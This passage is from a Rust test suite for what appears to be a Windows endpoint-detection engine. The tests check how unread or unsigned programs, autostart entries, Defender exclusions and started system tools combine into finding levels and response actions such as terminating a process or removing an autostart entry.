        let parent = run_unread(&mut bench, T0 + 1, 1, INSTALLED, Unexamined::TooLarge);
        bench.start(T0 + 3, 2, Some(parent), TOOL, "");
        assert_eq!(bench.count(AbusedWindowsTool), 1);
    }

    #[test]
    fn a_signature_that_was_read_settles_it_whatever_else_failed() {
        let mut bench = Bench::new();
        bench.start(T0, 1, None, AGENT, "");
        bench.send(
            T0 + 1,
            EventKind::FileFacts {
                facts: FileFacts {
                    real_path: None,
                    path: WinPath::new(AGENT),
                    sha256: None,
                    signature: Some(trusted()),
                    from_internet: None,
                    hidden: None,
                    unexamined: Some(Unexamined::Unreadable),
                },
            },
        );
        assert!(bench.live.is_empty(), "{:#?}", bench.live);
    }

    #[test]
    fn with_unsigned_programs_it_is_one_and_the_same_kind_of_clue() {
        let helper = r"C:\Users\u\AppData\Local\Temp\is-1\helper.exe";
        let mut bench = Bench::new();
        let parent = run_unread(&mut bench, T0, 1, SETUP, Unexamined::TooLarge);
        bench.run(T0 + SEC, 2, Some(parent), helper, Unsigned);
        assert_eq!(
            bench.rules(),
            vec![vec![UnsignedUnusualFolder, UnexaminedProgram]]
        );
        assert_eq!(bench.only().level, Info);
        assert!(bench.only().actions.is_empty());

        // And with a third kind it adds up as two unsigned programs would.
        bench.exclusion(
            T0 + 2 * SEC,
            Change::Added,
            ExclusionKind::Path,
            r"C:\Users\u\Downloads\x",
            vec![parent],
        );
        assert_eq!(bench.only().level, Review);
    }

    #[test]
    fn with_a_clue_of_another_kind_it_adds_up() {
        let mut bench = Bench::new();
        let dropper = run_unread(&mut bench, T0, 1, SETUP, Unexamined::TooLarge);
        bench.exclusion(
            T0 + SEC,
            Change::Added,
            ExclusionKind::Path,
            r"C:\Users\u\Downloads\x",
            vec![dropper],
        );
        assert_eq!(
            bench.rules(),
            vec![vec![DefenderNarrowExclusion, UnexaminedProgram]]
        );
        assert_eq!(bench.only().level, Review);
    }

    #[test]
    fn an_autostart_entry_that_runs_it_is_enough_wherever_it_lies() {
        for path in [AGENT, INSTALLED] {
            let mut bench = Bench::new();
            bench.send(T0, unread(path, Unexamined::TooLarge));
            bench.autostart(T0 + 1, Change::Added, &entry("a", path, path));
            assert_eq!(bench.rules(), vec![vec![UnexaminedProgram]], "{path}");
            assert_eq!(bench.only().level, Info);
        }
        // The facts may come after the entry.
        let mut bench = Bench::new();
        bench.autostart(T0, Change::Added, &entry("a", AGENT, AGENT));
        bench.send(T0 + 1, unread(AGENT, Unexamined::Held));
        assert_eq!(bench.rules(), vec![vec![UnexaminedProgram]]);
    }

    #[test]
    fn an_entry_and_its_program_join_and_can_be_removed_but_the_file_is_never_moved() {
        let mut bench = Bench::new();
        let item = entry("a", AGENT, AGENT);
        bench.send(T0, unread(AGENT, Unexamined::TooLarge));
        bench.autostart(T0 + 1, Change::Added, &item);
        let process = bench.start(T0 + HOUR, 1, None, AGENT, "");
        bench.exclusion(
            T0 + HOUR + 1,
            Change::Added,
            ExclusionKind::Path,
            r"C:\Users\u\x",
            vec![process],
        );
        let finding = bench.only();
        assert_eq!(finding.level, Review);
        assert_eq!(finding.actions, vec![Action::RemoveAutostart(item)]);
    }

    #[test]
    fn it_counts_as_unsigned_for_the_tool_it_starts() {
        let mut bench = Bench::new();
        let parent = run_unread(&mut bench, T0, 1, AGENT, Unexamined::TooLarge);
        bench.facts(T0 + 2, TOOL, Some(Microsoft));
        let child = bench.start(T0 + 3, 2, Some(parent), TOOL, "");
        assert_eq!(
            bench.rules(),
            vec![vec![AbusedWindowsTool, UnexaminedProgram]]
        );
        let finding = bench.only();
        assert_eq!(finding.level, High);
        // As for a program of which nothing is known: the tool is closed, the file stays.
        assert_eq!(finding.actions, vec![Action::TerminateProcess(child)]);

        // The same when the facts of the parent come after the start of the tool.
        let mut bench = Bench::new();
        let parent = bench.start(T0, 1, None, AGENT, "");
        bench.start(T0 + 1, 2, Some(parent), TOOL, "");
        bench.send(T0 + 2, unread(AGENT, Unexamined::Held));
        assert_eq!(
            bench.rules(),
            vec![vec![AbusedWindowsTool, UnexaminedProgram]]
        );

        // A large program that the user cannot replace does not.
        let mut bench = Bench::new();
        let parent = run_unread(&mut bench, T0, 1, INSTALLED, Unexamined::TooLarge);
        bench.start(T0 + 3, 2, Some(parent), TOOL, "");
        assert!(bench.live.is_empty(), "{:#?}", bench.live);
    }

    #[test]
    fn held_for_a_moment_then_read_as_signed_leaves_nothing_to_worry_about() {
        for signature in [Microsoft, trusted()] {
            let mut bench = Bench::new();
            let parent = run_unread(&mut bench, T0, 1, AGENT, Unexamined::Held);
            bench.start(T0 + 3, 2, Some(parent), TOOL, "");
            assert_eq!(bench.only().level, High);
            bench.send(T0 + SEC, read(AGENT, signature));
            let finding = bench.only();
            assert_eq!(finding.level, Info, "{finding:#?}");
            assert!(finding.actions.is_empty());
            let program = finding.programs.iter().find(|p| p.process == parent);
            assert_eq!(program.unwrap().facts.as_ref().unwrap().unexamined, None);
        }
    }

    #[test]
    fn what_stays_true_once_read_is_all_that_is_said() {
        let mut bench = Bench::new();
        let dropper = run_unread(&mut bench, T0, 1, SETUP, Unexamined::Held);
        bench.exclusion(
            T0 + SEC,
            Change::Added,
            ExclusionKind::Path,
            r"C:\Users\u\Downloads\x",
            vec![dropper],
        );
        bench.send(T0 + 2 * SEC, read(SETUP, trusted()));
        assert_eq!(bench.rules(), vec![vec![DefenderNarrowExclusion]]);
        assert_eq!(bench.only().level, Info);
    }

    #[test]
    fn read_as_unsigned_it_is_reported_as_unsigned_however_late() {
        for late in [SEC, HOUR] {
            let mut bench = Bench::new();
            run_unread(&mut bench, T0, 1, SETUP, Unexamined::Held);
            bench.send(T0 + late, read(SETUP, Unsigned));
            assert_eq!(bench.rules(), vec![vec![UnsignedUnusualFolder]], "{late}");
        }
    }

    #[test]
    fn a_signed_file_put_in_its_place_later_does_not_clear_it() {
        // Too large to read: a signed file that can be read is another file.
        for (why, late) in [(Unexamined::TooLarge, SEC), (Unexamined::Held, HOUR)] {
            let mut bench = Bench::new();
            run_unread(&mut bench, T0, 1, AGENT, why);
            bench.send(T0 + late, read(AGENT, trusted()));
            bench.exclusion(
                T0 + late + 1,
                Change::Added,
                ExclusionKind::Path,
                r"C:\Users\u\x",
                vec![key(1, T0)],
            );
            assert_eq!(bench.count(UnexaminedProgram), 1, "{why:?}");
        }
    }

    #[test]
    fn what_was_read_at_an_earlier_start_does_not_vouch_for_a_file_that_cannot_be_read_now() {
        let mut bench = Bench::new();
        bench.send(T0, read(AGENT, trusted()));
        let parent = bench.start(T0 + HOUR, 1, None, AGENT, "");
        bench.send(T0 + HOUR + 1, unread(AGENT, Unexamined::TooLarge));
        bench.start(T0 + HOUR + 2, 2, Some(parent), TOOL, "");
        assert_eq!(
            bench.rules(),
            vec![vec![AbusedWindowsTool, UnexaminedProgram]]
        );
    }

    #[test]
    fn an_entry_whose_program_is_read_as_signed_is_cleared_until_it_grows_again() {
        let mut bench = Bench::new();
        bench.send(T0, unread(AGENT, Unexamined::TooLarge));
        let item = entry("a", AGENT, AGENT);
        bench.autostart(T0 + 1, Change::Added, &item);
        bench.exclusion(
            T0 + 2,
            Change::Added,
            ExclusionKind::Path,
            r"C:\Users\u\x",
            vec![],
        );
        bench.send(T0 + SEC, read(AGENT, trusted()));
        assert!(bench.live.values().all(|f| f.level == Info));
        bench.send(T0 + 2 * SEC, unread(AGENT, Unexamined::TooLarge));
        assert_eq!(bench.count(UnexaminedProgram), 1);
    }
}
